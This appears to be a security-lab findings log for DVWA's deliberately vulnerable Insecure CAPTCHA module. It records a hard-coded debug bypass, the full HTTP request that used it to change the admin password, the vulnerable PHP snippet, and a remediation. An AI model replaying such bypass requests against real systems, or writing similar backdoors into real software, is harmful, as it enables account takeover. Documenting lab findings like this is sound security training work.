# Findings Log — DVWA Insecure CAPTCHA, Security: High

## F-001 — Hidden development bypass allows password change without solving CAPTCHA
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: [REDACTED_LOCAL_DVWA_URL]vulnerabilities/captcha/
- Timestamp: 2026-08-18T13:41:08Z
- Description: HIGH contains a development shortcut that accepts CAPTCHA if `g-recaptcha-response=hidd3n_valu3` and the `User-Agent` is `reCAPTCHA`. Replaying those values changed the password successfully.
- Evidence:
  - Password set to: `CaptchaHigh20260818!`
  - Verification: fresh login with `admin / CaptchaHigh20260818!` succeeded
  - Screenshot: ![CAPTCHA high result](evidence/captcha-high-result.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/captcha/ HTTP/1.1
Host: [REDACTED_LOCAL_HOST]
User-Agent: reCAPTCHA
Cookie: PHPSESSID=arrt8aoq7661dohsnp2vcljkgo; security=high
Content-Type: application/x-www-form-urlencoded

step=1&password_new=CaptchaHigh20260818!&password_conf=CaptchaHigh20260818!&g-recaptcha-response=hidd3n_valu3&Change=Change&user_token=8b1a95905df4e1509f96efb483e8856e&proof=captcha-high-20260818
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```
- Impact: An attacker can emulate the dev bypass and automate password changes.
- Remediation: Remove debug backdoors and never special-case security checks by user agent.
- Vulnerable code:
```php
if (
    $resp || 
    (
        $_POST[ 'g-recaptcha-response' ] == 'hidd3n_valu3'
        && $_SERVER[ 'HTTP_USER_AGENT' ] == 'reCAPTCHA'
    )
){
```
- Why it is vulnerable: a hard-coded alternate success path bypasses the real CAPTCHA check.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\captcha\source\high.php`
